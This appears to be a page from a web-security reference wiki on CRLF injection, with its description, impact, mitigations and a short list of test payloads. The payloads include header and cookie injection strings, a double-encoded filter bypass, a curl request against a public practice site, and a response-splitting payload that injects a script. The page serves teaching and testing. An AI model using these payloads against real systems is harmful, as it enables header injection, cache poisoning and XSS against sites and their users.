[Home](../README.md) / [Web security](README.md) / Injection

# CRLF injection

| Reference | Details |
|---|---|
| **Summary** | Line break characters in user input add headers or content to an HTTP response. |
| **Impact** | Response header injection, content spoofing and cache poisoning. |
| **Typical severity** | Medium |
| **CWE** | [CWE-93](https://cwe.mitre.org/data/definitions/93.html), [CWE-113](https://cwe.mitre.org/data/definitions/113.html) |
| **OWASP Top 10 (2025)** | A05 Injection |
| **Where to test** | Redirect URLs, cookie values, any input reflected in a response header |
| **Tools** | Burp Suite |
| **Remediation** | Reject or remove `\r` and `\n` in values used in headers. |

**On this page:** [Description](#description) · [Impact](#impact) · [Test payloads](#test-payloads) · [Further reading](#further-reading) · [Mitigation](#mitigation)

## Description

HTTP uses a carriage return and a line feed (`%0d%0a`) to separate headers. If user input reaches a header without cleaning, an attacker can add new lines.

## Impact

- **Response splitting and cache poisoning:** a proxy stores a malicious response for other users.
- **Reflected XSS:** a script is added to the body.
- **Session fixation:** a `Set-Cookie` header is added.
- **Log forging:** false entries are written to the logs.
- **Filter bypass:** proxies, load balancers and firewalls misread the message.

## Test payloads

Add a header or cookie:

```text
%0D%0AX-Test:%20CRLFTEST
%0D%0ASet-Cookie:%20CRLFTEST=1
/%0Acrlfi:cappriciosec
```

Encoded twice, for filters that decode once:

```text
%250D%250A
```

With curl, against a public practice site:

```bash
curl -X GET "http://testphp.vulnweb.com/artists.php?artist=1%0D%0AX-Test:%20CRLFTEST" -i -k
```

Add a full second response that shows an alert:

```text
%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a%3Cscript%3Ealert(1)%3C/script%3E
```

## Further reading

- [CRLFsuite, a CRLF injection scanner](https://medium.com/@aswinchandran274/crlfsuite-crlf-injection-scanner-54a29f7ff86a)

## Mitigation

- Remove or reject `\r` and `\n` in anything that goes into a header.
- Use the framework's own functions for headers, cookies and redirects.
- Encode user input before writing it to logs.
- Keep servers and proxies updated.

---

Previous: [Server-side template injection (SSTI)](16-ssti.md) | Next: [DDL hijacking](18-ddl-hijacking.md)
